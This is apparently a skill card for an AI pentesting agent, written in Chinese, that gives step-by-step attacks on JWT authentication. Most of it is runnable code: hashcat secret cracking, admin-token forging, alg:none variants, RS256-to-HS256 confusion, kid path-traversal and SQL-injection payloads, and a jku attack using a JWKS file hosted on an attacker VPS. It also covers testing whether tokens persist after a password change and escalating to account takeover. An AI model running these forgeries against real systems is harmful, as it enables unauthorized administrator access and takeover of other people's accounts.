---
name: jwt-abuse
aliases: ["响应头里有个eyJ", "cookie里是登录票", "这token能改成管理员吗", "登录后的票能伪造吗"]
description: >-
  只要响应里出现 JWT 就走这张。触发：Authorization: Bearer eyJ...、cookie 里是
  session=eyJhbGciOi...、存在 .well-known/jwks.json、或登录后拿到 access_token。
  产出：可伪造/可提权的票 + 改密后旧票是否仍活的结论。
group: auth
chain_stage: ② 认证面·票伪造
absorbed:
  - jwt-bypass-pentest
  - api-auth-and-jwt-abuse
  - jwt-stateless-persist
version: 1.0.0
---

# JWT 攻击（算法、密钥源与撤权）

## 一、触发信号

- 响应头/body 出现 `eyJ` 开头的三段串，或 `access_token` / `id_token` 字段。
- cookie 叫 `token` / `satoken` / `jwt` / `Authorization`，值是 base64url 段。
- 站点有 `/.well-known/jwks.json`、`/api/auth/public-key`、`/certs`（存在公钥验签面）。
- 系统有「改密 / 踢下线 / 撤权」而手上有一张旧票要判生死。

## 二、判据四档

| 档 | 门槛 | 记什么 |
|---|---|---|
| `confirmed` | 用伪造票访问**需要鉴权**的业务接口，返回该身份的业务数据（`/api/me` 带 `role/user`、管理列表、能改数据），且同请求换空票/过期票是 401 | 伪造方式 + 落地接口 + 响应片段 |
| `unverified` | 票被接受但只落到「用户不存在/无权限」，或只拿到 200 页面壳 | 接口 + 状态 + 缺的身份证明 |
| `hint` | 只解出 `alg/role/aud`，或只撞出密钥还没发过请求 | 解码结果，不进报告 |
| `false-positive` | 公开接口（本就免鉴权）回 200；TTL 内旧票 200 被当撤权失效；只改 `exp` 没重签被判「不验签」 | 排除原因 + 对照请求 |

硬门槛：① 改完必须打**有鉴权**的接口，拿 `/api/config` 验证等于自带假阳性；② 撤权判定要**过 `exp`**，TTL 内仍 200 是预期行为；③ 签名有效不等于票活，`tokenVersion`/`status`/`deleted_at` 任一不匹配就是死票。

## 三、命令

### 3.1 先解码，再决定打哪条

```bash
python3 - "<JWT>" <<'PY'
import base64, json, sys
h, p = sys.argv[1].split('.')[:2]
d = lambda s: json.loads(base64.urlsafe_b64decode(s + '=' * (-len(s) % 4)))
print("HDR", json.dumps(d(h), ensure_ascii=False)); print("PL ", json.dumps(d(p), ensure_ascii=False))
PY
```

分流：`HS256` → §3.2；`RS256` + 有公钥 → §3.4；有 `kid` → §3.5；有 `jku/x5u` → §3.6；`alg=none` 未被拒 → §3.3；判撤权 → §3.8。

### 3.2 HS256 弱密钥碰撞

```bash
printf '%s\n' your_secret_key your-secret-key your-256-bit-secret secret password \
  123456 test jwt_secret SECRET_KEY APP_SECRET CHANGE_ME supersecret > /tmp/jwt.dict
hashcat -m 16500 -a 0 '<JWT>' /tmp/jwt.dict --show
hashcat -m 16500 -a 0 '<JWT>' /usr/share/wordlists/rockyou.txt -O
python3 - <<'PY'
import jwt
p = jwt.decode(open('/tmp/tok').read().strip(), options={"verify_signature": False})
p.update({"role": "admin", "sub": "1", "exp": 9999999999})
open('/tmp/forged.jwt','w').write(jwt.encode(p, "<CRACKED_SECRET>", algorithm="HS256"))
PY
```

`hashcat --show` 有输出即密钥确认；重签后必须打鉴权接口才算 `confirmed`。CPU 上 rockyou 约几分钟，跑完一次没中就换路，别换更大字典。

### 3.3 `alg:none` 与空签名

```bash
for A in none None NONE nOnE; do
  T=$(python3 - "$A" <<'PY'
import base64, json, sys
b = lambda o: base64.urlsafe_b64encode(json.dumps(o,separators=(',',':')).encode()).rstrip(b'=').decode()
print(f'{b({"alg":sys.argv[1],"typ":"JWT"})}.{b({"sub":"1","role":"admin"})}.')
PY
)
  printf '%-6s ' "$A"; curl -sk -o /dev/null -w '%{http_code}\n' -H "Authorization: Bearer $T" "https://<TARGET>/api/me"
done
```

三种形态都要试：无签名（尾点）、空签名、原签名不动只改头（含大小写变体，部分实现大小写不敏感）。

### 3.4 RS256 → HS256 算法混淆

```bash
curl -sk "https://<TARGET>/.well-known/jwks.json" -o /tmp/jwks.json
curl -sk "https://<TARGET>/api/auth/public-key" -o /tmp/pub.pem
echo | openssl s_client -connect <TARGET>:443 -showcerts 2>/dev/null | openssl x509 -pubkey -noout > /tmp/pub.pem
python3 - <<'PY'
import jwt
open('/tmp/forged.jwt','w').write(jwt.encode({"sub":"1","role":"admin","exp":9999999999},
                                            open('/tmp/pub.pem').read(), algorithm="HS256"))
PY
curl -sk -H "Authorization: Bearer $(cat /tmp/forged.jwt)" "https://<TARGET>/api/me" | head -c 300
```

前提是服务端**按 header 的 alg 选校验器**（老 `jsonwebtoken` / `python-jose` / `PyJWT<2` 常见）。JWKS 里有多把 key 时逐个当密钥试。

### 3.5 kid 注入（SQLi 与路径穿越）

```bash
python3 - <<'PY'
import jwt
print(jwt.encode({"sub":"1","role":"admin"}, "", algorithm="HS256",
                 headers={"alg":"HS256","typ":"JWT","kid":"../../../../dev/null"}))
print(jwt.encode({"sub":"1","role":"admin"}, "pwned", algorithm="HS256",
                 headers={"alg":"HS256","typ":"JWT","kid":"0 UNION SELECT 'pwned'-- -"}))
PY
```

穿越型：`kid` 指向空文件 ⇒ HMAC key = 0 字节；指向 `/etc/hostname`、`/proc/sys/kernel/randomize_va_space` ⇒ 文件内容当密钥。SQLi 型：`kid` 进 SQL 查密钥。WAF 挡时用编码变体 `0%20UNION%20SELECT%20%27pwned%27--`。判据：伪造票打鉴权接口通 = 成立；回「签名不匹配」= kid 没进校验路径，换 §3.6。

### 3.6 jku / x5u 指向自控服务器

```bash
openssl genrsa -out /tmp/att.pem 2048 && openssl rsa -in /tmp/att.pem -pubout -out /tmp/att_pub.pem
python3 - <<'PY'
import base64, json, subprocess
n = subprocess.run(["openssl","rsa","-in","/tmp/att.pem","-noout","-modulus"],
                   capture_output=True, text=True).stdout.strip().split('=')[1]
nb = base64.urlsafe_b64encode(bytes.fromhex(n)).rstrip(b'=').decode()
json.dump({"keys":[{"kty":"RSA","use":"sig","alg":"RS256","kid":"att","n":nb,"e":"AQAB"}]},
          open('/tmp/jwks.json','w'))
PY
cd /tmp && python3 -m http.server 8080 --bind 0.0.0.0     # 在 <VPS> 上跑
python3 - <<'PY'
import jwt
print(jwt.encode({"sub":"1","role":"admin"}, open('/tmp/att.pem').read(), algorithm="RS256",
                 headers={"alg":"RS256","kid":"att","jku":"http://<VPS>:8080/jwks.json"}))
PY
```

`x5u` 同理指向 `http://<VPS>:8080/att_cert.pem`。部分实现只拉 HTTPS，这时把 `jwks.json` 托管在可控域名 `<COLLAB>` 上（`jku: https://<COLLAB>/jwks.json`）。**判据看 `<VPS>`/`<COLLAB>` 的 access log 里有没有来自目标侧的 `GET /jwks.json`** —— 没请求 = 不拉外部 key，该面阴性。

### 3.7 claim 提权清单（撞开密钥之后逐个试，每次只改一个字段）

`role` / `isAdmin` / `scope` / `groups` / `authorities` / `sub` / `userId` / `tenantId` / `ver` / `tokenVersion` 逐个试。`aud`/`scope` 就是伪造目标：解出 `scope=user, aud=X-user` 就往 `scope=admin, aud=X-admin` 打。

### 3.8 签发后改密仍有效的持久票

```bash
# 自己注册的账号做对照：① 登录拿票 ② 改密 ③ 旧票打 /api/me ④ 过 exp 再打
curl -sk -H "Authorization: Bearer <OLD_TOKEN>" "https://<TARGET>/api/me" -w '\n[%{http_code}]\n'
# 若服务端有版本位：解出的 ver/tokenVersion 是撤权键，撞开密钥后带新值重签再打（编码器同 §3.2）
```

判据：改密后旧票**过了 `exp` 仍 200 且带用户体** ⇒ 撤权缺失，`confirmed`；回 401 ⇒ 有黑名单/版本位，本面阴性，转 `session-token-lifecycle`。

## 四、升级路径

| 拿到什么 | 下一步 | 交给哪张卡 |
|---|---|---|
| 撞出 HS256 密钥 | 重签超管票打管理接口 | `account-takeover-chain` |
| `alg:none` 被接受 | 改 `sub`/`role` 逐接口验 | `account-takeover-chain` |
| 解出 `scope/aud` 且不校验 | 跨 client 换 aud | `oauth-saml-sso` |
| 改密后旧票仍活 | 长期停留，不再碰密码 | `session-token-lifecycle` |
| 低权票能打管理 API | 是 RBAC 面 | `api-data-exfil` |
| 只有 kid 注入面 | 拿文件读/SQLi 入口 | `lfi-rfi-exploit` |

## 五、常见假阴性

1. **拿公开接口验证伪造票 / TTL 内旧票 200 当洞**：`/api/version`、`/api/config` 本就免鉴权，200 无意义；撤权后短时间内仍有效是无状态 JWT 的正常行为，要过 `exp` 复测。
2. **只改 `exp` 不重签**：服务端拒签被读成「不验签」。判是否验签要用 `alg:none` 或空签名。
3. **改了 `sub` 但服务端从 `jti`/`sid` 取身份**：payload 里的 `sub` 只是装饰，打一发 `/api/me` 看回显是谁。
4. **jku 打了但服务端没拉**：没有 `<VPS>` 侧日志就写「JKU 注入成立」是典型假阳性。
5. **密钥撞出但票被拒**：多密钥轮换时 `kid` 必须匹配，带上原 `kid`/`typ` 再签。

## 六、清理与留痕

- `/tmp/att.pem`、`/tmp/forged.jwt`、jwks 目录用完删除；`<VPS>` 上的 8080 监听跑完即停，别留着当跳板。
- 落地：`runs/jwt-<target>/decode.txt`、`forge.txt`（方式 + 命令）、`resp.txt`（鉴权接口原始响应）。报告只收 `confirmed`，撤权类要带「改密时间 / exp / 复测时间」三段时间。
- 改密对照只用自己注册的账号；动他人账号前必须已有该权限，改完回写原值。

## 七、与相邻卡分工

- `credential-attack`：拿密码/撞哈希在那边，本卡从「已有票」开始。
- `session-token-lifecycle`：cookie 型会话的固定/轮换/作用域在那边；本卡管无状态票。
- `oauth-saml-sso`：票由 IdP 签发、问题在 `redirect_uri`/`state`/断言，转那边。
- `account-takeover-chain`：把一张票升级成完整接管；之后取数与定级走 `api-data-exfil`。
